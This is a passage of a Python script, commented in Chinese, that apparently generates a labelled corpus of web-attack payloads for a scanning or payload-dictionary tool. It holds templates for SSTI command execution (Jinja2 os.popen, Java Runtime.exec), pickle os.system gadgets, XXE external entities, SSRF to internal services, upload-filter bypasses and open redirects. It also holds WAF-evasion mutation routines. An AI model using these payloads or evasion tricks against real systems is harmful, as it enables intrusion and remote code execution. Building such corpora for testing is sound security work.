        ("ftp://{t}:21/", {"egress": "ftp", "target": "internal_service"}),
        ("http://{t}:2375/version", {"egress": "http", "target": "internal_service"}),
        ("http://{t}:9200/_cat/indices", {"egress": "http", "target": "internal_service"}),
        ("http://{t}:8080/manager/html", {"egress": "http", "target": "internal_service"}),
        ("http://{t}:3000/api/v1/health", {"egress": "http", "target": "internal_service"}),
        ("http://{t}:5000/debug", {"egress": "http", "target": "internal_service"}),
        ("http://{t}:9090/metrics", {"egress": "http", "target": "internal_service"}),
    ),
    "upload": (
        ("shell.{t}", {"ext_policy": "blacklist"}),
        ("shell.{t}.jpg", {"ext_policy": "blacklist"}),
        ("avatar.{t}.png", {"ext_policy": "mime_trust"}),
        ("shell.php.{t}", {"ext_policy": "whitelist_bypass"}),
        ("SHELL.{t}", {"ext_policy": "blacklist"}),
        ("photo.jpg.{t}", {"ext_policy": "whitelist_bypass"}),
        ("shell.{t}.gif", {"ext_policy": "mime_trust"}),
        ("img.png.{t}", {"ext_policy": "whitelist_bypass"}),
        ("doc.pdf.{t}", {"ext_policy": "whitelist_bypass"}),
        ("shell.{t};.jpg", {"ext_policy": "blacklist"}),
        ("shell.{t}%20.jpg", {"ext_policy": "blacklist"}),
        ("a.b.{t}", {"ext_policy": "blacklist"}),
        ("shell.{t}.jpeg", {"ext_policy": "mime_trust"}),
        ("logo.png.{t}", {"ext_policy": "whitelist_bypass"}),
        ("thumb.{t}", {"ext_policy": "blacklist"}),
    ),
    "ssti": (
        ("{{7*{t}}}", {"engine": "jinja2"}),
        ("${7*{t}}", {"engine": "jsp_el"}),
        ("<%= 7*{t} %>", {"engine": "erb"}),
        ("#{7*{t}}", {"engine": "ruby"}),
        ("{{self.__class__.__mro__[{t}]}}", {"engine": "jinja2"}),
        ("{{request.args.x|int + {t}}}", {"engine": "jinja2"}),
        ("${T(java.lang.Runtime).getRuntime().exec('id{t}')}", {"engine": "jsp_el"}),
        ("<%= {t} * {t} %>", {"engine": "erb"}),
        ("{{ ''.__class__.__mro__[{t}].__subclasses__() }}", {"engine": "jinja2"}),
        ("${'{t}'*{t}}", {"engine": "freemarker"}),
        ("{{cycler.__init__.__globals__.os.popen('id').read({t})}}", {"engine": "jinja2"}),
        ("<#assign x={t}*{t}>${x}", {"engine": "freemarker"}),
        ("{{ {t}*{t} | attr('real') }}", {"engine": "jinja2"}),
        ("{{range({t})|list|length}}", {"engine": "jinja2"}),
        ("{{(('{t}'|int))*{t}}}", {"engine": "jinja2"}),
    ),
    # 反序列化：payload 用转义字节写（\\xNN），token 落在数字/字节位上，长度前缀不变
    "deserialization": (
        ('O:8:"stdClass":1:{s:2:"id";i:{t};}', {"format": "php"}),
        ('a:2:{i:0;O:8:"stdClass":1:{s:2:"id";i:{t};}i:1;s:4:"test";}', {"format": "php"}),
        ('O:4:"Test":2:{s:2:"id";i:{t};s:4:"name";s:4:"demo";}', {"format": "php"}),
        ('O:11:"ArrayObject":1:{s:2:"id";i:{t};}', {"format": "php"}),
        ('O:3:"Foo":1:{s:4:"body";O:8:"stdClass":1:{s:2:"id";i:{t};}}', {"format": "php"}),
        ('a:1:{s:2:"id";i:{t};}', {"format": "php"}),
        ("\\x80\\x04cbuiltins\\neval\\nK{t}\\x85R.", {"format": "python"}),
        ("\\x80\\x05cbuiltins\\neval\\nK{t}\\x85R.", {"format": "python"}),
        ("\\x80\\x04cos\\nsystem\\nK{t}\\x85R.", {"format": "python"}),
        ("\\x80\\x04cposix\\nsystem\\nK{t}\\x85R.", {"format": "python"}),
        ("\\x04\\x08o:\\x0bObject\\x08:\\x06idi{t}", {"format": "ruby"}),
        ("\\x04\\x08o:\\x0eTestSubject\\x09:\\x06id\\x06i{t}", {"format": "ruby"}),
        ("\\xac\\xed\\x00\\x05sr\\x00\\x12com.example.Gadget\\x00\\x00\\x00\\x00\\x00\\x00\\x00\\x00\\x00\\x02\\x00\\x01I\\x00\\x04cmd\\x00\\x00\\x00\\x0{t}", {"format": "java"}),
        ("\\xac\\xed\\x00\\x05sr\\x00\\x12com.example.Gadget\\x00\\x00\\x00\\x00\\x00\\x00\\x00\\x00\\x00\\x02\\x00\\x01I\\x00\\x03cmd\\x00\\x00\\x00\\x0{t}", {"format": "java"}),
        ("\\xac\\xed\\x00\\x05sr\\x00\\x12com.example.Gadget\\x00\\x00\\x00\\x00\\x00\\x00\\x00\\x00\\x00\\x02\\x00\\x02I\\x00\\x03cmd\\x00\\x00\\x00\\x0{t}", {"format": "java"}),
    ),
    "xxe": (
        ('<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "{t}">]><r>&x;</r>', {"parser": "libxml"}),
        ('<!DOCTYPE r [<!ENTITY x SYSTEM "{t}">]><r><s>&x;</s></r>', {"parser": "dotnet"}),
        ('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE r [<!ENTITY x SYSTEM "{t}">]><r><a>&x;</a></r>', {"parser": "libxml"}),
        ('<!DOCTYPE r [<!ENTITY % p SYSTEM "{t}"> %p;]><r>1</r>', {"parser": "libxml"}),
        ('<!DOCTYPE r [<!ENTITY x SYSTEM "{t}"><!ENTITY y "&x;">]><r>&y;</r>', {"parser": "java_dom"}),
        ('<!DOCTYPE r [ <!ENTITY x SYSTEM "{t}"> ]><r><a>&x;</a></r>', {"parser": "dotnet"}),
        ('<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x PUBLIC "-//x//EN" "{t}">]><r>&x;</r>', {"parser": "libxml"}),
        ('<!DOCTYPE r [<!ELEMENT r (#PCDATA)><!ENTITY x SYSTEM "{t}">]><r>&x;</r>', {"parser": "expat"}),
        ('<!DOCTYPE r [<!ENTITY x SYSTEM "{t}"><!ENTITY z "abc">]><r>&z;&x;</r>', {"parser": "java_dom"}),
        ('<!DOCTYPE r [<!ENTITY x SYSTEM "{t}">]><soap:Envelope xmlns:soap="http://x/"><soap:Body>&x;</soap:Body></soap:Envelope>', {"parser": "dotnet"}),
        ('<!DOCTYPE r [<!ENTITY x SYSTEM "{t}">]><r>&x;&x;</r>', {"parser": "libxml"}),
        ('<!DOCTYPE r [<!ENTITY % f SYSTEM "{t}">%f;<!ENTITY x "1">]><r>&x;</r>', {"parser": "libxml"}),
        ("<!DOCTYPE r [<!ENTITY x SYSTEM '{t}'>]><r>&x;</r>", {"parser": "libxml"}),
        ('<!DOCTYPE r [<!ENTITY x SYSTEM "{t}">]><r><a b="c">&x;</a></r>', {"parser": "expat"}),
        ('<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "{t}">]><r n="1">&x;<v>2</v></r>', {"parser": "libxml"}),
    ),
    "open_redirect": (
        ("https://{t}/", {"flow": "login"}),
        ("//{t}/", {"flow": "login"}),
        ("https://{t}", {"flow": "oauth"}),
        ("/\\{t}/", {"flow": "login"}),
        ("https:{t}", {"flow": "oauth"}),
        ("http://{t}/login", {"flow": "login"}),
        ("///{t}/", {"flow": "logout"}),
        ("https://{t}\\@app.internal/", {"flow": "oauth"}),
        ("//{t}/v1/", {"flow": "login"}),
        ("https://app.internal.{t}/", {"flow": "oauth"}),
        ("/redirect?url=https://{t}/", {"flow": "login"}),
        ("https://{t}/%2f..", {"flow": "oauth"}),
        ("https://{t}/?q=1", {"flow": "logout"}),
        ("%2f%2f{t}%2f", {"flow": "login"}),
        ("https:/{t}/", {"flow": "oauth"}),
    ),
}

# 引号语境 / 允许的变形方向（按类取子集，避免给路径类编出无意义的"大小写"）
CLASS_QUOTES = {
    "sqli": ("none", "single", "double", "escaped"),
    "xss": ("none", "single", "double", "escaped"),
    "cmdi": ("none", "single", "double"),
    "lfi": ("none",),
    "ssrf": ("none",),
    "upload": ("none",),
    "ssti": ("none", "single", "double", "escaped"),
    "xxe": ("none",),
    "deserialization": ("none",),
    "open_redirect": ("none",),
}
CLASS_MUTATIONS = {
    "sqli": ("comment", "case", "encoding", "whitespace", "unicode", "chunked", "hpp"),
    "xss": ("case", "encoding", "whitespace", "unicode", "chunked", "hpp"),
    "cmdi": ("comment", "whitespace", "encoding", "unicode", "chunked", "hpp"),
    "lfi": ("encoding", "unicode", "chunked", "hpp"),
    "ssrf": ("encoding", "unicode", "chunked", "hpp"),
    "upload": ("case", "encoding", "unicode", "chunked", "hpp"),
    "ssti": ("whitespace", "encoding", "unicode", "chunked", "hpp"),
    "xxe": ("whitespace", "encoding", "unicode", "chunked", "hpp"),
    "deserialization": ("encoding", "unicode", "chunked", "hpp"),
    "open_redirect": ("case", "encoding", "unicode", "chunked", "hpp"),
}
CLASS_EXTRA_HINTS = {
    "sqli": ("comment", "case"),
    "xss": ("case", "encoding"),
    "cmdi": ("whitespace", "comment"),
    "lfi": ("encoding", "unicode"),
    "ssrf": ("encoding", "unicode"),
    "upload": ("case", "encoding"),
    "ssti": ("whitespace", "encoding"),
    "xxe": ("whitespace", "encoding"),
    "deserialization": ("encoding", "unicode"),
    "open_redirect": ("encoding", "case"),
}
# 语境里的 content-type / magic 组合（upload 的静态校验要看这一对）
UPLOAD_CT = (
    ("image/png", "png"),
    ("image/jpeg", "jpeg"),
    ("image/gif", "gif"),
    ("text/plain", "none"),
    ("application/octet-stream", "none"),
    ("multipart/form-data", "none"),
)


# --------------------------------------------------------------------------
# 变形（payload 层：改字符不改语义）
# --------------------------------------------------------------------------
_CASE_WORDS = {
    "sqli": re.compile(r"(?i)\b(or|and|union|select|sleep|if|exists|cast|between|waitfor|like)\b"),
    "xss": re.compile(r"(?i)(script|alert|javascript|on[a-z]+)"),
}
_ENC_CHARS = set("<>()'\";|&{}[]:/.\\`")


def _pct_encode(text: str) -> str:
    out = []
    for ch in text:
        if ch in _ENC_CHARS:
            out.append("%%%02X" % ord(ch))
        else:
            out.append(ch)
    res = "".join(out)
    if res == text:
        res = "%%%02X" % ord(text[0]) + text[1:]
    return res


_UNI_TARGET = {
    "sqli": "'", "xss": "<", "cmdi": ";", "lfi": ".", "ssrf": ":",
    "upload": ".", "ssti": "{", "xxe": "<", "deserialization": ":",
    "open_redirect": "/",
}


def _unicode_escape(text: str, cls: str) -> str:
    ch = _UNI_TARGET[cls]
    idx = text.find(ch)
    if idx < 0:
        idx, ch = 0, text[0]
    return text[:idx] + "\\u%04x" % ord(ch) + text[idx + 1:]


def mutate(cls: str, mutation: str, payload: str) -> str:
    """把变形方向真的作用到 payload 文本上（chunked/hpp 作用在传输层，文本不动）。"""
    if mutation == "case":
        rx = _CASE_WORDS.get(cls)
        if rx is not None:
            return rx.sub(lambda m: m.group(0).upper(), payload, count=1)
        if cls == "upload":
            head, _, ext = payload.rpartition(".")
            return f"{head}.{ext.upper()}" if head else payload.upper()
        if cls == "open_redirect":
            return re.sub(r"(?i)^https?", lambda m: m.group(0).upper(), payload, count=1)
        return payload
    if mutation == "encoding":
        return _pct_encode(payload)
    if mutation == "unicode":
        return _unicode_escape(payload, cls)
    if mutation == "whitespace":
        if " " in payload:
            filler = {"sqli": "/**/", "cmdi": "${IFS}", "xss": "\t", "ssti": "\t", "xxe": "\n"}
            return payload.replace(" ", filler.get(cls, "\t"), 1)
        if cls in ("ssti", "xxe"):
            return re.sub(r"^(\{\{|\$\{)", r"\1 ", payload, count=1)
        if cls == "cmdi":
            return re.sub(r"^([;|&`])", r"\1${IFS}", payload, count=1)
        return payload
    if mutation == "comment":
        if cls == "sqli":
            return re.sub(r"\b(OR|AND|UNION)\b", lambda m: f"/**/{m.group(0)}/**/", payload, count=1)
        if cls == "cmdi":
            return payload + " #"
        return payload
    return payload  # chunked / hpp


# --------------------------------------------------------------------------
# 反例构造：每条都是"真被判死"的降级变体（negative 的来源）
# --------------------------------------------------------------------------
def _drop_sql_terminator(dec: str) -> str:
    out = re.sub(r"\s*(--\s*-?|#)\s*$", "", dec)
    if out.count("'") % 2 == 0 and out.count('"') % 2 == 0:
        out += "'"
    return out


def _defect_sqli(kind: str, dec: str, entry: dict) -> str:
    if kind == "quote_unclosed":
        return _drop_sql_terminator(dec)
    if kind == "paren_mismatch":
        return dec.replace(")", "", 1) if ")" in dec else dec + "("
    if kind == "keyword_missing":
        out = re.sub(r"(?i)\b(union|select|or|and|sleep|if|exists|cast|between|waitfor|like)\b", "", dec)
        if out == dec:
            out = dec.replace("=", "")
        return out
    return dec


def _defect_xss(kind: str, dec: str, entry: dict) -> str:
    if kind == "handler_empty":
        out = re.sub(r"(?i)(\bon[a-z]+\s*=\s*)([\"']?)[^\s>]*", r"\1\2", dec)
        return out if out != dec else dec.replace(")", "")
    if kind == "script_unclosed":
        out = dec.replace("</script>", "")
        return out if out != dec else dec.replace(")", "")
    if kind == "js_paren_mismatch":
        return dec.replace(")", "")
    return dec


def _defect_cmdi(kind: str, dec: str, entry: dict) -> str:
    if kind == "separator_missing":
        out = re.sub(r"\$\(|;|\|\||\||&&|&|`|\n|\r", "", dec)
        return out if out != dec else dec[1:]
    if kind == "command_token_unknown":
        # 校验器看的是最后一段命令，所以要坏就坏最后那个命令词
        hits = list(re.finditer(
            r"(?i)\b(id|whoami|uname|hostname|pwd|ls|cat|nslookup|ping|echo)\b", dec))
        if hits:
            last = hits[-1]
            return dec[: last.start()] + "zzq" + dec[last.end():]
        return dec + "zzq"
    if kind == "subshell_unbalanced":
        if "$(" in dec:
            return dec.replace(")", "", 1)
        if dec.count("`") >= 2:
            return dec.replace("`", "", 1)
        return re.sub(r"\$\(|;|\|\||\||&&|&|`|\n|\r", "", dec)
    return dec


def _defect_lfi(kind: str, dec: str, entry: dict) -> str:
    if kind == "traversal_missing":
        # 把「点串+斜杠」整体塌成单个斜杠：任何编码形态都不再留下 ../
        return re.sub(r"\.+[/\\]+", "/", dec)
    if kind == "target_missing":
        # 截到最后一个分隔符之后什么都不剩：目录走完了但没有目标文件
        cut = max(dec.rfind("/"), dec.rfind("\\"))
        return dec[: cut + 1] if cut >= 0 else dec
    if kind == "dot_count_invalid":
        # 段被手改成单点（.../ 不是穿越段），保证不再出现 ".."
        return re.sub(r"\.\.", ".d", dec)
    return dec


def _defect_ssrf(kind: str, dec: str, entry: dict) -> str:
    if kind == "scheme_missing":
        return re.sub(r"^[A-Za-z][A-Za-z0-9+.\-]*://", "", dec)
    if kind == "public_host":
        u = urlparse(dec)
        try:
            port = f":{u.port}" if u.port else ""
        except ValueError:
            port = ""
        return f"{u.scheme}://example.com{port}{u.path or '/'}"
    if kind == "port_out_of_range":
        u = urlparse(dec)
        host = u.hostname or "127.0.0.1"
        return f"{u.scheme}://{host}:99999{u.path or '/'}"
    return dec


def _defect_upload(kind: str, dec: str, entry: dict) -> str:
    ctx = entry["context"]
    if kind == "content_type_rejected":
        ctx["content_type"] = "application/x-msdownload"
        return dec
    if kind == "magic_mismatch":
        ctx["magic"] = "gif" if ctx.get("magic") != "gif" else "png"
        return dec
    if kind == "filename_traversal":
        return "../" + dec
    return dec


def _defect_ssti(kind: str, dec: str, entry: dict) -> str:
    if kind == "delim_unclosed":
        for closer in ("}}", "%>", "#>"):
            if dec.rstrip().endswith(closer):
                return dec.rstrip()[: -len(closer)] + {"}}": "}", "%>": "%", "#>": "#"}[closer]
        return dec[:-1]
    if kind == "bracket_mismatch":
        return dec.replace(")", "", 1) if ")" in dec else dec + "("
    if kind == "expression_missing":
        out = re.sub(r"\d+\s*[*+\-/]\s*\d+", "zz", dec)
        out = re.sub(r"(__class__|__mro__|__globals__|__subclasses__|config|self|cycler|"
                     r"lipsum|request|popen|getRuntime|attr|range|int|T)\b", "zz", out)
        return out if out != dec else re.sub(r"\d+", "", dec)
    return dec


def _defect_xxe(kind: str, dec: str, entry: dict) -> str:
    if kind == "doctype_missing":
        return re.sub(r"<!DOCTYPE[^\]]*\]>", "", dec, count=1)
    if kind == "entity_undefined":
        body_at = dec.find("]>")
        if body_at < 0:
            return dec + "&zz;"
        head, body = dec[:body_at + 2], dec[body_at + 2:]
        return head + re.sub(r"&([A-Za-z_][\w.\-]*);", "&zz;", body)
    if kind == "entity_not_external":
        return re.sub(r"\b(SYSTEM|PUBLIC)\b", "INTERNAL", dec)
    return dec


def _defect_deser(kind: str, dec: str, entry: dict) -> str:
    if kind == "prefix_corrupt":
        for src, dst in (
            ("\\x80\\x04", "\\x80\\x09"),
            ("\\xac\\xed", "\\xac\\xee"),
            ("\\x04\\x08", "\\x04\\x09"),
            ("rO0AB", "rO0AC"),
        ):
            if dec.startswith(src):
                return dst + dec[len(src):]
        if dec.startswith("O:"):
            return "P:" + dec[2:]
        return "X" + dec
    if kind == "structure_truncate":
        return dec[: max(4, len(dec) * 3 // 4)]
    return dec


def _defect_open_redirect(kind: str, dec: str, entry: dict) -> str:
    if kind == "safe_relative":
        return "/dashboard"
    if kind == "non_http_scheme":
        return "javascript:alert(1)"
    if kind == "same_host":
        return f"https://{_TARGET_HOST}/account"
    return dec


_DEFECTS = {
    "sqli": ("quote_unclosed", "paren_mismatch", "keyword_missing", "waf_blacklist_hit"),
    "xss": ("handler_empty", "script_unclosed", "js_paren_mismatch", "waf_blacklist_hit"),
    "cmdi": ("separator_missing", "command_token_unknown", "subshell_unbalanced", "waf_blacklist_hit"),
    "lfi": ("traversal_missing", "target_missing", "dot_count_invalid", "waf_blacklist_hit"),
    "ssrf": ("scheme_missing", "public_host", "port_out_of_range", "waf_blacklist_hit"),
    "upload": ("content_type_rejected", "magic_mismatch", "filename_traversal", "waf_blacklist_hit"),
    "ssti": ("delim_unclosed", "bracket_mismatch", "expression_missing", "waf_blacklist_hit"),
    "xxe": ("doctype_missing", "entity_undefined", "entity_not_external", "waf_blacklist_hit"),
    "deserialization": ("prefix_corrupt", "structure_truncate", "waf_blacklist_hit"),
    "open_redirect": ("safe_relative", "non_http_scheme", "same_host", "waf_blacklist_hit"),
}
_DEFECT_FN = {
    "sqli": _defect_sqli, "xss": _defect_xss, "cmdi": _defect_cmdi, "lfi": _defect_lfi,
    "ssrf": _defect_ssrf, "upload": _defect_upload, "ssti": _defect_ssti,
    "xxe": _defect_xxe, "deserialization": _defect_deser, "open_redirect": _defect_open_redirect,
}


# --------------------------------------------------------------------------
# 主体生成
# --------------------------------------------------------------------------
def _payload_for(cls: str, index: int, tokens: list[str]) -> tuple[str, dict]:
    """按 (模板, token) 取一条 payload 与其语境元数据；index 落在矩阵的 150 个格子上。"""
    templates = _TEMPLATES[cls]
    per_token = len(tokens)
    t_idx, tok_idx = divmod(index, per_token)
    text, meta = templates[t_idx % len(templates)]
    token = tokens[tok_idx % per_token]
    # 用 replace 而不是 str.format：模板里有大量字面 { }（SSTI/XXE/序列化），转义会掩盖真身
    return text.replace("{t}", token), dict(meta)


def _hints_for(cls: str, mutation: str, waf: str) -> list[str]:
    hints = [mutation]
    for extra in CLASS_EXTRA_HINTS[cls]:
        if len(hints) >= 2:
            break
        if extra not in hints:
            hints.append(extra)
    if waf != "unknown" and not (set(hints) & _EVASION_HINTS[cls]):
        fallback = _EVASION_FALLBACK[cls]
        if fallback not in hints:
            hints.append(fallback)
    return hints


def _quote_of(cls: str, payload: str) -> str:
    """引号维必须描述**这条 payload 实际所处的引号语境**，不能跟着轮转走。

    xxe / 反序列化的引号是语法自带的，不是注入语境，统一记 none。
    """
    if cls in ("xxe", "deserialization"):
        return "none"
    dec = decode(payload)
    if re.search(r"\\['\"]", dec):
        return "escaped"
    i_s, i_d = dec.find("'"), dec.find('"')
    if i_s < 0 and i_d < 0:
        return "none"
    if i_s < 0:
        return "double"
    if i_d < 0:
        return "single"
    return "single" if i_s < i_d else "double"


def _ssrf_target(entry: dict) -> str:
    """内网目标分类跟着 host 走（模板只决定协议与路径）。"""
    try:
        host = urlparse(decode(entry["payload"]).strip()).hostname
    except ValueError:
        return "internal_service"
    ip = _to_ip(host or "")
    if ip is None:
        return "unresolved"
    if ip.is_link_local:
        return "metadata"
    if ip.is_loopback:
        return "loopback"
    return "internal_service"


def _sha1(*parts: str) -> str:
    h = hashlib.sha1()
    for p in parts:
        h.update(p.encode("utf-8"))
        h.update(b"\x00")
    return h.hexdigest()


def _build_class(cls: str, quota: int, rnd: random.Random) -> list[dict]:
    tokens = list(TOKENS[cls])
    rnd.shuffle(tokens)
    capacity = len(tokens) * len(_TEMPLATES[cls])
    if quota > capacity:
        raise ValueError(f"{cls}: quota {quota} > matrix capacity {capacity}")
    q_off = rnd.randrange(0, 97)
    w_off = rnd.randrange(0, 89)
    items: list[dict] = []
    for j in range(quota):
        raw, meta = _payload_for(cls, j, tokens)
        mutations = CLASS_MUTATIONS[cls]
        mutation = mutations[(j + q_off) % len(mutations)]
        waf = WAFS[(j + q_off + w_off) % len(WAFS)]
        error_visible = (j // 2) % 2 == 0
        payload = mutate(cls, mutation, raw)
        ctx = dict(meta)
        ctx["param"] = PARAMS[(j + w_off) % len(PARAMS)]
        if cls == "upload":
            ct, magic = UPLOAD_CT[(j + q_off) % len(UPLOAD_CT)]
            ctx["content_type"] = ct
            ctx["magic"] = magic
        if mutation in TRANSPORT_MUTATIONS:
            ctx["transport"] = mutation
        entry = {
            "id": f"{cls}-{j + 1:04d}",
            "class": cls,
            "sink": SINK_OF[cls],
            "payload": payload,
            "context": ctx,
            "precondition": {
                "sink": SINK_OF[cls],
                "quote": "none",
                "error_visible": error_visible,
                "waf": waf,
                "bypass_hint": _hints_for(cls, mutation, waf),
            },
            "target_fp": "",
            "state": "candidate",
            "verified": False,
            "evidence_id": "",
            "source": SOURCE,
        }
        static_ok = mutation in STATIC_MUTATIONS
        defect = None
        if static_ok and j % 4 == 3:
            kinds = _DEFECTS[cls]
            defect = kinds[(j // 4) % len(kinds)]
            if defect == "waf_blacklist_hit":
                entry["precondition"]["waf"] = "modsecurity"
                entry["precondition"]["bypass_hint"] = [NON_EVASION_HINT[cls]]
            else:
                # 降级变体一律落在"裸字符"上：再 decode 一次，避免残留 %2e/\u003b
                # 在校验器里又拼回原样
                entry["payload"] = decode(_DEFECT_FN[cls](defect, decode(entry["payload"]), entry))
        # 裸 NUL 留在 JSON 里会坑坏按行读的工具；线上发的也是 %00 这种形态
        entry["payload"] = entry["payload"].replace("\x00", "%00")
        # target_fp / 引号维 / 内网分类都落在**最终** payload 上（降级变体会改它）
        if cls == "ssrf":
            entry["context"]["target"] = _ssrf_target(entry)
        quote = _quote_of(cls, entry["payload"])
        if quote not in CLASS_QUOTES[cls]:
            raise RuntimeError(f"{entry['id']}: derived quote {quote} not allowed")
        entry["precondition"]["quote"] = quote
        # 五维在 context 里放一份标量镜像：payload_dict.index_key() 先读 context
        # （它的 SEED_ENTRIES 就是这么写的），缺镜像时语料在四维索引里全落 unset，
        # 下游查库会静默查不到。precondition 仍是 P4-03 的严格形态（bypass_hint 数组）。
        pre = entry["precondition"]
        entry["context"].update({
            "sink": pre["sink"],
            "quote": pre["quote"],
            "error_visible": pre["error_visible"],
            "waf": pre["waf"],
            "bypass_hint": pre["bypass_hint"][0],
        })
        entry["target_fp"] = "sha1:" + _sha1(
            cls, SINK_OF[cls], entry["payload"],
            json.dumps(entry["context"], sort_keys=True, ensure_ascii=False))
        ok, reason = validate_entry(entry)
        if defect and ok:
            raise RuntimeError(f"{entry['id']}: defect {defect} did not invalidate payload")
        if static_ok:
            if ok:
                entry["state"] = "verified"
                entry["verified"] = True
                entry["evidence_id"] = "local-validate:" + _sha1(
                    cls, entry["payload"],
                    json.dumps(entry["context"], sort_keys=True, ensure_ascii=False))[:8]
            else:
                entry["state"] = "negative"
                entry["negative_reason"] = reason
        else:
            if not ok:
                raise RuntimeError(
                    f"{entry['id']}: transport-level variant failed static check ({reason})"
                )
            entry["state"] = "seeded"
        validate_schema(entry)
        items.append(entry)
    return items


def dedupe_by_id(items: list[dict]) -> list[dict]:
    """按 id 去重（保序）；矩阵本身不该撞 id，撞了就说明矩阵塌了。"""
    seen: set[str] = set()
    out: list[dict] = []
    for it in items:
        if it["id"] in seen:
            continue
        seen.add(it["id"])
        out.append(it)
    return out


def build_corpus(count: int = DEFAULT_COUNT, seed: int = DEFAULT_SEED) -> list[dict]:
    if count <= 0:
        raise ValueError("count must be positive")
    rnd = random.Random(seed)
    base, rem = divmod(count, len(VULN_CLASSES))
    items: list[dict] = []
    for i, cls in enumerate(VULN_CLASSES):
        quota = base + (1 if i < rem else 0)
        if quota:
            items.extend(_build_class(cls, quota, rnd))
    items = dedupe_by_id(items)
    if len(items) < count:
        raise RuntimeError(f"generated {len(items)} < requested {count}")
    return items


def summarize(items: list[dict]) -> dict:
    states = {s: 0 for s in STATES}
    for it in items:
        states[it["state"]] = states.get(it["state"], 0) + 1
    verified = sum(1 for it in items if it.get("verified") is True or it["state"] == "verified")
    negative = sum(1 for it in items if it["state"] == "negative")
    payloads = {it["payload"] for it in items}
    sigs = {
        (it["class"], it["payload"], json.dumps(it["context"], sort_keys=True, ensure_ascii=False),
         json.dumps(it["precondition"], sort_keys=True, ensure_ascii=False))
        for it in items
    }
    return {
        "count": len(items),
        "verified": verified,
        "negative": negative,
        "seeded": states.get("seeded", 0),
        "distinct_payload": len(payloads),
        "distinct_signature": len(sigs),
        "classes": len({it["class"] for it in items}),
    }


def write_corpus(path: pathlib.Path, items: list[dict]) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(
        json.dumps(items, ensure_ascii=False, indent=1) + "\n",
        encoding="utf-8",
    )


def main(argv: list[str] | None = None) -> int:
    ap = argparse.ArgumentParser(description="生成 payload 语料（P4-02/P4-05）")
    ap.add_argument("--out", default=str(DEFAULT_OUT), help="输出文件（默认 data/payload-corpus/...）")
    ap.add_argument("--count", type=int, default=DEFAULT_COUNT, help="条目数（默认 1500）")
    ap.add_argument("--seed", type=int, default=DEFAULT_SEED, help="随机种子（默认 20261214）")
    ap.add_argument("--check-only", action="store_true", help="只统计，不写文件")
    args = ap.parse_args(argv)
    items = build_corpus(count=args.count, seed=args.seed)
    stats = summarize(items)
    if args.count >= DEFAULT_COUNT and (stats["verified"] < 300 or stats["negative"] < 100):
        print(json.dumps(stats, ensure_ascii=True))
        print("ERROR: verified>=300 / negative>=100 not satisfied", file=sys.stderr)
        return 2
    out = pathlib.Path(args.out)
    if not args.check_only:
        write_corpus(out, items)
    stats["out"] = "" if args.check_only else str(out)
    stats["bytes"] = out.stat().st_size if (not args.check_only and out.exists()) else 0
    print(json.dumps(stats, ensure_ascii=True))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
